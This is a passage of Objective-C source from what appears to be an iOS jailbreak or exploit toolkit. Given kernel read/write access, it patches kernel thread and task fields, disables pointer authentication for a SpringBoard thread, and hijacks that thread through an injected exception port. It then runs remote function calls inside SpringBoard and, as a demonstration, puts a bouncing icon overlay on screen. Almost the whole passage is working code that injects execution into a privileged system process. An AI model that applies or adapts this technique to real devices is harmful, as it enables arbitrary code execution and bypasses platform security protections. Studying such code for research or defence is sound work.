    NSString* iconPath = [NSBundle.mainBundle pathForResource:@"AppIcon76x76@2x~ipad" ofType:@"png"];
    if (!iconPath.length) return RCFail(error, 166, @"Terminus icon is missing from the app bundle");

    enum { RCOverlayRegisterCount = 10, RCOverlayChunkSize = RCOverlayRegisterCount * sizeof(uint64_t), RCOverlayStringCapacity = 0x200, RCOverlayBufferSize = 0x400 };
    char strings[RCOverlayStringCapacity] = {0};
    size_t length = 0, pathOffset = 0, keyXOffset = 0, keyYOffset = 0, nameXOffset = 0, nameYOffset = 0;
    if (!RCAppendCString(strings, sizeof(strings), &length, iconPath.fileSystemRepresentation, &pathOffset) || !RCAppendCString(strings, sizeof(strings), &length, "position.x", &keyXOffset) ||
        !RCAppendCString(strings, sizeof(strings), &length, "position.y", &keyYOffset) || !RCAppendCString(strings, sizeof(strings), &length, "bounce-x", &nameXOffset) ||
        !RCAppendCString(strings, sizeof(strings), &length, "bounce-y", &nameYOffset)) {
        return RCFail(error, 166, @"Terminus overlay string table is too large");
    }

    uint64_t arguments[8] = {RCOverlayBufferSize};
    uint64_t buffer = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, mallocFn, arguments, 1, NULL, 0, &buffer, error, @"overlay-malloc") || !buffer)
        return NO;
    /* SpringBoard owns this 1 KiB buffer for the overlay lifetime. setjmp
     * copies each 80-byte string-table chunk from x19-x28 into that buffer. */
    for (size_t offset = 0; offset < length; offset += RCOverlayChunkSize) {
        uint64_t savedRegisters[RCOverlayRegisterCount] = {0};
        size_t amount = MIN(sizeof(savedRegisters), length - offset);
        memcpy(savedRegisters, strings + offset, amount);
        arguments[0] = buffer + offset;
        if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, setjmpFn, arguments, 1, savedRegisters, 10, NULL, error, @"overlay-copy"))
            return NO;
    }

    uint64_t app = 0, windows = 0, host = 0, scene = 0;
    uint64_t window = 0, path = 0, image = 0, imageView = 0, layer = 0;
#define RC_MESSAGE(receiver, selector, count, a1, a2, output) \
    RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, receiver, selector, count, a1, a2, 0, 0, output, error)
    if (!RC_MESSAGE(appClass, "sharedApplication", 0, 0, 0, &app) || !RC_MESSAGE(app, "windows", 0, 0, 0, &windows) || !RC_MESSAGE(windows, "firstObject", 0, 0, 0, &host) ||
        !RC_MESSAGE(host, "windowScene", 0, 0, 0, &scene) || !scene || !RC_MESSAGE(windowClass, "alloc", 0, 0, 0, &window) || !RC_MESSAGE(window, "initWithWindowScene:", 1, scene, 0, &window) ||
        !window || !RC_MESSAGE(window, "setUserInteractionEnabled:", 1, 0, 0, NULL) || !RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + pathOffset, 0, &path) || !path ||
        !RC_MESSAGE(imageClass, "imageWithContentsOfFile:", 1, path, 0, &image) || !image)
        return NO;

    uint64_t cgImage = 0, scaledImage = 0;
    arguments[0] = 2;
    arguments[1] = 0;
    if (!RC_MESSAGE(image, "CGImage", 0, 0, 0, &cgImage) || !cgImage ||
        !RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL, error, @"icon-scale") ||
        !RC_MESSAGE(imageClass, "imageWithCGImage:scale:orientation:", 2, cgImage, 0, &scaledImage) || !scaledImage || !RC_MESSAGE(imageViewClass, "alloc", 0, 0, 0, &imageView) ||
        !RC_MESSAGE(imageView, "initWithImage:", 1, scaledImage, 0, &imageView) || !imageView || !RC_MESSAGE(window, "addSubview:", 1, imageView, 0, NULL) ||
        !RC_MESSAGE(imageView, "layer", 0, 0, 0, &layer) || !layer)
        return NO;

    BOOL (^addBounce)(size_t, size_t, int, int, uint64_t) = ^BOOL(size_t keyOffset, size_t nameOffset, int from, int to, uint64_t duration) {
      uint64_t key = 0, name = 0, animation = 0, fromValue = 0, toValue = 0;
      if (!RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + keyOffset, 0, &key) || !RC_MESSAGE(stringClass, "stringWithUTF8String:", 1, buffer + nameOffset, 0, &name) ||
          !RC_MESSAGE(animationClass, "animationWithKeyPath:", 1, key, 0, &animation) || !animation || !RC_MESSAGE(numberClass, "numberWithInt:", 1, (uint64_t)from, 0, &fromValue) ||
          !RC_MESSAGE(numberClass, "numberWithInt:", 1, (uint64_t)to, 0, &toValue) || !key || !name || !fromValue || !toValue)
          return NO;
      if (!RC_MESSAGE(animation, "setFromValue:", 1, fromValue, 0, NULL) || !RC_MESSAGE(animation, "setToValue:", 1, toValue, 0, NULL)) return NO;
      uint64_t durationArguments[2] = {duration, 0};
      uint64_t repeatArguments[2] = {1000000000, 0};
      return RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, durationArguments, 2, NULL, 0, NULL, error, @"bounce-duration") &&
             RC_MESSAGE(animation, "setDuration:", 0, 0, 0, NULL) &&
             RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, repeatArguments, 2, NULL, 0, NULL, error, @"bounce-repeat") &&
             RC_MESSAGE(animation, "setRepeatDuration:", 0, 0, 0, NULL) && RC_MESSAGE(animation, "setAutoreverses:", 1, 1, 0, NULL) &&
             RC_MESSAGE(layer, "addAnimation:forKey:", 2, animation, name, NULL);
    };
    if (!addBounce(keyXOffset, nameXOffset, 50, 325, 2) || !addBounce(keyYOffset, nameYOffset, 50, 617, 3)) return NO;

    /* difftime returns the window level in floating-point register d0.
     * The following Objective-C call consumes that value without changing it. */
    arguments[0] = 1000000;
    arguments[1] = 0;
    if (!RCDuoRemoteDispatch(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, difftimeFn, arguments, 2, NULL, 0, NULL, error, @"window-level") ||
        !RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, window, "setWindowLevel:", 0, 0, 0, 0, 0, NULL, error) ||
        !RCDuoRemoteMessage(space, targetThread, targetOriginalOptions, exceptionPort, pending, pendingActive, objcMsgSend, window, "setHidden:", 1, 0, 0, 0, 0, NULL, error)) {
        return NO;
    }
#undef RC_MESSAGE
    RCLog(logger, @"RC DUO CALL overlay=PASS window=0x%016llx icon=bouncing-terminus", window);
    return YES;
}
static BOOL RCRunDuoRemoteCall(krw_log_block_t logger, NSError** error) {
    if (gRCDuoWorkerIOQuarantined) return RCFail(error, 2, @"a previous RemoteCall retained unsafe kernel state; reboot required");
    if (!RCDemoCurrentLayout()) return RCFail(error, 1, @"RemoteCall requires a resolved layout");
    if (!krw_info().kernelBase) return RCFail(error, 2, @"KRW is not initialized");
    KRWInfo info = krw_info();
    // Require the live worker created for this KRW session.
    if (!gRCDuoWorkerIO.state || gRCDuoWorkerIO.pendingScript) return RCFail(error, 68, @"RemoteCall requires an authenticated worker I/O session on this boot");
    const RCDemoLayout* o = RCDemoCurrentLayout();
    NSError* operationError = nil;
    mach_port_t dummyThreadMach = MACH_PORT_NULL, exceptionPort = MACH_PORT_NULL;
    uint64_t selfTask = 0, dummyThread = 0, dummyTro = 0;
    uint64_t targetProc = 0, targetTask = 0, targetThread = 0, targetTro = 0;
    uint32_t targetCtid = 0;
    uint32_t selfSharedCacheSlide = 0, targetSharedCacheSlide = 0;
    uint64_t targetOriginalOptions = 0, targetOriginalMachineFlagsWord = 0, originalActionsPointer = 0, originalGuardWord = 0;
    uint64_t originalMachInfo = 0, originalCode = 0, originalASTWord = 0;
    uint64_t guardWordAddress = 0, deliverGuardWord = 0;
    uint64_t machInfoAddress = 0, codeAddress = 0, astWordAddress = 0;
    uint64_t guardCode = 0, machInfo = RCOSReasonGuard;
    uint64_t astBit = 0, astWord = 0;
    exception_mask_t masks = EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION | EXC_MASK_BREAKPOINT | EXC_MASK_ARITHMETIC;
    BOOL actionsMayBeInstalled = NO, dummyMutexSafe = YES, guardPatched = NO, guardFieldsPatched = NO;
    BOOL injectionPatched = NO, postWakeRestored = NO;
    BOOL pendingActive = NO;
    BOOL postTargetQuiesced = NO, targetNoPtrauthEnabled = NO;
    RCDuoAddressSpace addressSpace = {0};
    RCDuoExceptionMessage pending = {0};
    RCDuoThreadState originalState = {0};
    BOOL success = NO;
    RCLog(logger, @"RC DUO BEGIN slide=0x%016llx", info.kernelSlide);
    pid_t springBoardPID = -1;
    selfTask = o->self_task;
    if (!RCResolveProcByName("SpringBoard", &targetProc, &springBoardPID, &operationError)) {
        goto cleanup;
    }
    if (!RCDemoResolveTaskForProc(targetProc, &targetTask, &targetThread, &targetTro, &targetCtid)) {
        operationError = RCError(24, @"process task lookup failed");
        goto cleanup;
    }
    BOOL translateSharedCache = o->task_shared_region_slide != 0;
    if (translateSharedCache && (!RCRead32(selfTask + o->task_shared_region_slide, &selfSharedCacheSlide, &operationError, @"remote-call self shared-cache slide") ||
                                 !RCRead32(targetTask + o->task_shared_region_slide, &targetSharedCacheSlide, &operationError, @"remote-call target shared-cache slide"))) {
        goto cleanup;
    }
    if (RCDemoPIDForName("SpringBoard") != springBoardPID) {
        operationError = RCError(40, @"PID hash target no longer matches live SpringBoard");
        goto cleanup;
    }
    if (!RCRead64(targetTro + RCThreadROActionsOffset, &originalActionsPointer, &operationError, @"thread_ro exception actions") ||
        !RCRead64(targetThread + RCThreadOptionsOffset, &targetOriginalOptions, &operationError, @"target original thread options") ||
        !RCRead64(targetThread + RCThreadMachineFlagsOffset, &targetOriginalMachineFlagsWord, &operationError, @"target original machine flags"))
        goto cleanup;
    BOOL originalActionPortsClear = YES;
    if (!RCExceptionActionPortsAreClear(originalActionsPointer, masks, o->exception_action_size, &originalActionPortsClear, &operationError, @"original target exception actions")) goto cleanup;
    if (!originalActionPortsClear) {
        operationError = RCError(59, @"target thread already has exception actions; reboot required");
        goto cleanup;
    }
    if (targetOriginalOptions & RCThreadInMachException) {
        operationError = RCError(109, @"target thread was already handling a Mach exception");
        goto cleanup;
    }
    // Snapshot all guard fields before the handoff can replace thread_ro.
    guardWordAddress = targetTask + (o->task_exc_guard & ~7U);
    machInfoAddress = targetThread + o->thread_mach_exc_os_reason;
    codeAddress = targetThread + o->thread_mach_exc_code;
    astWordAddress = targetThread + (o->thread_ast & ~7U);
    if (!RCRead64(guardWordAddress, &originalGuardWord, &operationError, @"task_exc_guard qword") || !RCRead64(machInfoAddress, &originalMachInfo, &operationError, @"thread mach_exc info") ||
        !RCRead64(codeAddress, &originalCode, &operationError, @"thread mach_exc code") || !RCRead64(astWordAddress, &originalASTWord, &operationError, @"thread AST qword"))
        goto cleanup;
    unsigned guardShift = (o->task_exc_guard & 7U) * 8U;
    uint32_t guard = (uint32_t)(originalGuardWord >> guardShift);
    if (guard & 0xffff0000U) {
        operationError = RCError(44, @"task_exc_guard high bits were nonzero");
        goto cleanup;
    }
    uint32_t deliverGuard = (guard & ~(TASK_EXC_GUARD_MP_CORPSE | TASK_EXC_GUARD_MP_FATAL)) | TASK_EXC_GUARD_MP_DELIVER;
    uint64_t guardMask = UINT64_C(0xffffffff) << guardShift;
    deliverGuardWord = (originalGuardWord & ~guardMask) | ((uint64_t)deliverGuard << guardShift);
    guardCode = ((uint64_t)GUARD_TYPE_MACH_PORT << 61) | ((uint64_t)kGUARD_EXC_INVALID_RIGHT << 32) | UINT64_C(0xf503);
    unsigned astShift = (o->thread_ast & 7U) * 8U;
    astBit = (uint64_t)RCASTGuard << astShift;
    astWord = originalASTWord | astBit;
    if (originalASTWord & astBit) {
        operationError = RCError(63, @"target thread already carried AST_GUARD");
        goto cleanup;
    }
    if (machInfo <= originalMachInfo || guardCode <= originalCode) {
        operationError = RCError(67, @"guard exception fields were not monotonic on H18");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO TARGET pid=%d proc=0x%016llx task=0x%016llx thread=0x%016llx tro=0x%016llx ctid=0x%x list=head-oldest", springBoardPID, targetProc, targetTask, targetThread, targetTro,
          targetCtid);
    exceptionPort = RCCreateExceptionPort(&operationError);
    if (!MACH_PORT_VALID(exceptionPort)) goto cleanup;
    if (thread_create(mach_task_self(), &dummyThreadMach) != KERN_SUCCESS || !RCResolvePortKobject(selfTask, dummyThreadMach, &dummyThread, &operationError) ||
        !RCReadPointer(dummyThread + o->thread_t_tro, &dummyTro, &operationError, @"dummy thread_ro")) {
        if (!operationError) operationError = RCError(42, @"dummy thread could not be resolved for the TRO dance");
        goto cleanup;
    }
    void* getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    if (!getpidSymbol) {
        operationError = RCError(45, @"dlsym(getpid) failed");
        goto cleanup;
    }
    addressSpace.localSharedCacheSlide = selfSharedCacheSlide;
    addressSpace.targetSharedCacheSlide = targetSharedCacheSlide;
    addressSpace.translateSharedCache = translateSharedCache;
    /* ForceQuit's session model disables cross-task pointer authentication
     * before the first exception. On this exact arm64e.x1 kernel, both state
     * conversion directions test thread+0x100 bit 0 and emit/accept a
     * canonical ARM_THREAD_STATE64 with NO_PTRAUTH. That makes the original
     * exception snapshot replayable and avoids forging a kernel-signed PC.
     * Keep the bit for this SpringBoard thread's lifetime so another launch
     * on the same boot can use the same proven state mode. */
    if (!RCDuoEnableNoPtrauthThreadState(targetThread, targetOriginalMachineFlagsWord, &operationError)) goto cleanup;
    targetNoPtrauthEnabled = YES;
    // Preserve the neighboring task field while enabling nonfatal delivery.
    guardPatched = YES;
    if (!RCWrite64(guardWordAddress, deliverGuardWord, &operationError, @"task_exc_guard delivery")) goto cleanup;
    uint64_t guardReadback = 0;
    if (!RCRead64(guardWordAddress, &guardReadback, &operationError, @"task_exc_guard delivery readback") || guardReadback != deliverGuardWord) {
        if (!operationError) operationError = RCError(66, [NSString stringWithFormat:@"task_exc_guard readback mismatch: got=0x%016llx expected=0x%016llx", guardReadback, deliverGuardWord]);
        goto cleanup;
    }
    // Verify target fields before thread_ro can be replaced.
    if (!RCWrite64(machInfoAddress, machInfo, &operationError, @"thread mach_exc guard type")) goto cleanup;
    guardFieldsPatched = YES;
    if (!RCWrite64(codeAddress, guardCode, &operationError, @"thread mach_exc guard code")) goto cleanup;
    uint64_t armedMachInfo = 0, armedCode = 0;
    if (!RCRead64(machInfoAddress, &armedMachInfo, &operationError, @"thread mach_exc guard type readback") ||
        !RCRead64(codeAddress, &armedCode, &operationError, @"thread mach_exc guard code readback") || armedMachInfo != machInfo || armedCode != guardCode) {
        if (!operationError)
            operationError =
                RCError(64, [NSString stringWithFormat:@"thread guard-field readback mismatch: info=0x%016llx/0x%016llx code=0x%016llx/0x%016llx", armedMachInfo, machInfo, armedCode, guardCode]);
        goto cleanup;
    }
    // Drain the last thread_ro read before XNU can retire that allocation.
    if (!RCQuiesceTransport(180000, &operationError, @"pre-tro")) {
        goto cleanup;
    }
    RCDuoTROPostWakePlan postWake = {
        .triggerAddress = astWordAddress,
        .triggerValue = astWord,
        .restoreAddress = {machInfoAddress, codeAddress},
        .restoreValue = {originalMachInfo, originalCode},
    };
    if (!RCSetExceptionPortWithTRODance(selfTask, targetTro, dummyThreadMach, dummyThread, dummyTro, masks, exceptionPort, &postWake, &actionsMayBeInstalled, &dummyMutexSafe, logger, &operationError))
        goto cleanup;
    actionsMayBeInstalled = YES;
    // The worker arms AST_GUARD only after the action is live.
    injectionPatched = YES;
    if (!RCWaitException(exceptionPort, &pending, 10000, &operationError, @"SpringBoard EXC_GUARD")) goto cleanup;
    pendingActive = YES;
    if (!RCExceptionIsInjectedGuard(&pending, guardCode)) {
        operationError = RCError(65, [NSString stringWithFormat:@"first trap was not the injected EXC_GUARD: exception=%u code=0x%016llx", pending.exception, pending.codeCount ? pending.code[0] : 0]);
        goto cleanup;
    }
    if (!RCDuoWorkerIOTRORestore(&gRCDuoWorkerIO, &operationError)) goto cleanup;
    postWakeRestored = YES;
    guardFieldsPatched = NO;
    injectionPatched = NO;
    originalState = pending.state;
    if (!targetNoPtrauthEnabled || !(originalState.flags & RCArmThreadState64NoPtrauth) || !originalState.pc || originalState.pc > kDuoUserVAMask || !originalState.sp ||
        originalState.sp > kDuoUserVAMask) {
        operationError = RCError(168, @"target did not deliver a canonical no-ptrauth state");
        goto cleanup;
    }
    uint64_t remotePID = 0;
    BOOL getpidPassed = RCDuoRemoteDispatch(&addressSpace, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, (uint64_t)(uintptr_t)getpidSymbol, NULL, 0, NULL, 0,
                                            &remotePID, &operationError, @"getpid");
    pid_t observedPID = (pid_t)remotePID;
    BOOL overlayPassed =
        getpidPassed && observedPID == springBoardPID && RCDuoRunOverlay(&addressSpace, targetThread, targetOriginalOptions, exceptionPort, &pending, &pendingActive, logger, &operationError);
    if (getpidPassed && observedPID != springBoardPID && !operationError) {
        operationError = RCError(46, [NSString stringWithFormat:@"remote getpid returned %d, expected %d", observedPID, springBoardPID]);
    }
    if (!pendingActive) goto cleanup;
    BOOL validReturnTrap = pending.exception == EXC_BAD_ACCESS && pending.codeCount >= 2 && pending.code[1] == UINT64_C(0x401);
    RCDuoThreadState restoreState = validReturnTrap ? originalState : pending.state;
    if (validReturnTrap && (!(restoreState.flags & RCArmThreadState64NoPtrauth) || !restoreState.pc || restoreState.pc > kDuoUserVAMask || !restoreState.sp || restoreState.sp > kDuoUserVAMask)) {
        operationError = RCError(168, @"final restore state was not the canonical NO_PTRAUTH snapshot");
        goto cleanup;
    }
    if (!RCWrite64(guardWordAddress, originalGuardWord, &operationError, @"task_exc_guard restore")) goto cleanup;
    guardPatched = NO;
    if (!RCPrepareCrossProcessExceptionReply(targetThread, targetOriginalOptions, @"restore", &operationError)) goto cleanup;
    if (!RCReplyException(&pending, &restoreState, &operationError, @"SpringBoard original state")) goto cleanup;
    pendingActive = NO;
    /* A rejected state reply re-delivers the 0x401 fault immediately. Keep
     * servicing the port long enough to prove that SpringBoard actually left
     * exception delivery instead of declaring success and causing a respring. */
    if (RCWaitException(exceptionPort, &pending, 750, NULL, @"SpringBoard restore verification")) {
        pendingActive = YES;
        operationError = RCError(169, @"final thread-state restore was rejected");
        goto cleanup;
    }
    // Keep helper objects alive until every delayed model unload completes.
    if (!RCQuiesceTransport(180000, &operationError, @"post-target-resume")) goto cleanup;
    postTargetQuiesced = YES;
    RCLog(logger, @"RC DUO RESULT function=getpid value=%d expected=%d", observedPID, springBoardPID);
    if (!overlayPassed) {
        if (!operationError) operationError = RCError(167, @"RemoteCall overlay failed");
        goto cleanup;
    }
    // Resolve the replacement thread_ro, then let XNU clear its signed action.
    {
        uint64_t liveTargetTro = 0, liveDummyTro = 0;
        uint64_t liveOwner = 0, liveProc = 0, liveTask = 0;
        uint64_t liveActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro, &liveTargetTro, &operationError, @"live target thread_ro for handler clear") ||
            !RCReadPointer(dummyThread + o->thread_t_tro, &liveDummyTro, &operationError, @"live dummy thread_ro for handler clear") ||
            !RCReadPointer(liveTargetTro + RCThreadROOwnerOffset, &liveOwner, &operationError, @"live thread_ro owner") ||
            !RCReadPointer(liveTargetTro + RCThreadROProcOffset, &liveProc, &operationError, @"live thread_ro proc") ||
            !RCReadPointer(liveTargetTro + RCThreadROTaskOffset, &liveTask, &operationError, @"live thread_ro task") ||
            !RCRead64(liveTargetTro + RCThreadROActionsOffset, &liveActions, &operationError, @"live thread_ro exception actions") || liveOwner != targetThread || liveProc != targetProc ||
            liveTask != targetTask) {
            if (!operationError) operationError = RCError(170, @"live target thread_ro did not match before handler clear");
            goto cleanup;
        }
        if (liveActions != 0) {
            BOOL clearMayHaveChangedActions = NO;
            BOOL clearDummyMutexSafe = YES;
            if (!RCSetExceptionPortWithTRODance(selfTask, liveTargetTro, dummyThreadMach, dummyThread, liveDummyTro, masks, MACH_PORT_NULL, NULL, &clearMayHaveChangedActions, &clearDummyMutexSafe,
                                                logger, &operationError)) {
                if (!clearDummyMutexSafe) dummyMutexSafe = NO;
                goto cleanup;
            }
            if (!clearDummyMutexSafe) {
                dummyMutexSafe = NO;
                operationError = RCError(170, @"handler-clear dummy mutex was not released");
                goto cleanup;
            }
            if (!RCQuiesceTransport(180000, &operationError, @"post-handler-clear")) goto cleanup;
        }
        uint64_t clearedTro = 0, clearedOwner = 0;
        uint64_t clearedProc = 0, clearedTask = 0, clearedActions = 0;
        if (!RCReadPointer(targetThread + o->thread_t_tro, &clearedTro, &operationError, @"cleared target thread_ro") ||
            !RCReadPointer(clearedTro + RCThreadROOwnerOffset, &clearedOwner, &operationError, @"cleared thread_ro owner") ||
            !RCReadPointer(clearedTro + RCThreadROProcOffset, &clearedProc, &operationError, @"cleared thread_ro proc") ||
            !RCReadPointer(clearedTro + RCThreadROTaskOffset, &clearedTask, &operationError, @"cleared thread_ro task") ||
            !RCRead64(clearedTro + RCThreadROActionsOffset, &clearedActions, &operationError, @"cleared thread_ro exception actions") || clearedOwner != targetThread || clearedProc != targetProc ||
            clearedTask != targetTask) {
            if (!operationError) operationError = RCError(170, @"target thread_ro did not match after handler clear");
            goto cleanup;
        }
        BOOL clearedActionPorts = NO;
        if (!RCExceptionActionPortsAreClear(clearedActions, masks, o->exception_action_size, &clearedActionPorts, &operationError, @"cleared target exception actions") || !clearedActionPorts) {
            if (!operationError) operationError = RCError(170, @"target exception-action ports did not clear through XNU");
            goto cleanup;
        }
        uint64_t restoredMachineFlags = targetOriginalMachineFlagsWord;
        uint64_t machineFlagsReadback = 0;
        if (!RCWrite64(targetThread + RCThreadMachineFlagsOffset, restoredMachineFlags, &operationError, @"target machine flags restore") ||
            !RCRead64(targetThread + RCThreadMachineFlagsOffset, &machineFlagsReadback, &operationError, @"target machine flags restore readback") || machineFlagsReadback != restoredMachineFlags) {
            if (!operationError) operationError = RCError(170, @"target machine flags did not restore");
            goto cleanup;
        }
        targetNoPtrauthEnabled = NO;
        actionsMayBeInstalled = NO;
    }
    RCLog(logger, @"RC DUO PASS function=remote-call pid=%d thread=0x%016llx restore=state,fields,task-guard,machine-flags handler=cleared", observedPID, targetThread);
    success = YES;
cleanup:
    if (gRCDuoWorkerIO.postWakeScript && !postWakeRestored) {
        NSError* restoreError = nil;
        if (RCDuoWorkerIOTRORestore(&gRCDuoWorkerIO, &restoreError)) {
            postWakeRestored = YES;
            injectionPatched = NO;
            guardFieldsPatched = NO;
        } else if (!operationError) {
            operationError = restoreError;
        }
    }
    // After AST issue, only a received exception provides a safe recovery state.
    if (injectionPatched && !pendingActive) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger, @"RC DUO CLEANUP target_quarantined=1 reason=not-parked ast_armed=1 reboot_required=1");
    }
    if (!injectionPatched && guardFieldsPatched && (pendingActive || !actionsMayBeInstalled)) {
        BOOL fieldsRestored = RCWrite64(machInfoAddress, originalMachInfo, NULL, @"cleanup mach_exc info") && RCWrite64(codeAddress, originalCode, NULL, @"cleanup mach_exc code");
        if (fieldsRestored) guardFieldsPatched = NO;
    }
    BOOL firstGuardPending = pendingActive && pending.exception == EXC_GUARD;
    if (!injectionPatched && guardPatched && (pendingActive || !actionsMayBeInstalled) && !firstGuardPending) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL, @"cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger, @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    // Retain the process and port if SpringBoard may still reference the action.
    if (actionsMayBeInstalled) {
        gRCDuoWorkerIOQuarantined = YES;
        RCLog(logger, @"RC DUO CLEANUP target_handler_retained=1 reason=threads-ro-rotated reboot_required=1");
    }
    if (!success && pendingActive) {
        NSError* replyError = nil;
        const RCDuoThreadState* failureState = targetNoPtrauthEnabled && (originalState.flags & RCArmThreadState64NoPtrauth) ? &originalState : &pending.state;
        if (!RCPrepareCrossProcessExceptionReply(targetThread, targetOriginalOptions, @"failure", &replyError) || !RCReplyException(&pending, failureState, &replyError, @"failure restore")) {
            RCLog(logger, @"RC DUO CLEANUP reply_failed=%@", replyError.localizedDescription ?: @"unknown");
        } else {
            pendingActive = NO;
        }
    }
    if (!injectionPatched && guardPatched && !pendingActive) {
        if (RCWrite64(guardWordAddress, originalGuardWord, NULL, @"post-reply cleanup task_exc_guard")) {
            guardPatched = NO;
            RCLog(logger, @"RC DUO CLEANUP guard_restored=1 exact_store=1");
        } else {
            RCLog(logger, @"RC DUO CLEANUP guard_restore_failed=1 reboot_required=1");
        }
    }
    BOOL helperReleaseSafe = postTargetQuiesced;
    if (!pendingActive && !helperReleaseSafe && MACH_PORT_VALID(dummyThreadMach)) {
        helperReleaseSafe = RCQuiesceTransport(180000, NULL, @"cleanup-helpers");
    }
    if (MACH_PORT_VALID(dummyThreadMach)) {
        if (dummyMutexSafe && helperReleaseSafe) {
            thread_terminate(dummyThreadMach);
            mach_port_deallocate(mach_task_self(), dummyThreadMach);
        } else {
            gRCDuoWorkerIOQuarantined = YES;
            RCLog(logger, @"RC DUO CLEANUP dummy_quarantined=1 reason=mutex-or-unload-unproven reboot_required=1");
        }
    }
    if (!actionsMayBeInstalled) RCDestroyPort(exceptionPort);
    if (!success && error) {
        *error = operationError ?: RCError(99, @"RemoteCall failed");
    }
    if (!success) {
        RCLog(logger, @"RC DUO FAIL error=%@", operationError.localizedDescription ?: @"unknown");
    }
    return success;
}

BOOL krw_duo_remote_call(krw_log_block_t logger, NSError** error) {
    if (gRCDuoWorkerIO.state || !RCDuoWorkerIOConnect(&gRCDuoWorkerIO, error)) return NO;
    BOOL passed = RCRunDuoRemoteCall(logger, error);
    if (!gRCDuoWorkerIOQuarantined) {
        if (krw_transport_quiesce(180000) == KRWStatusOK) RCDuoWorkerIOClose(&gRCDuoWorkerIO);
        if (gRCDuoWorkerIO.state) {
            gRCDuoWorkerIOQuarantined = YES;
            if (error && !*error) *error = RCError(171, @"RemoteCall worker cleanup failed; reboot required");
            passed = NO;
        }
    }
    return passed;
}
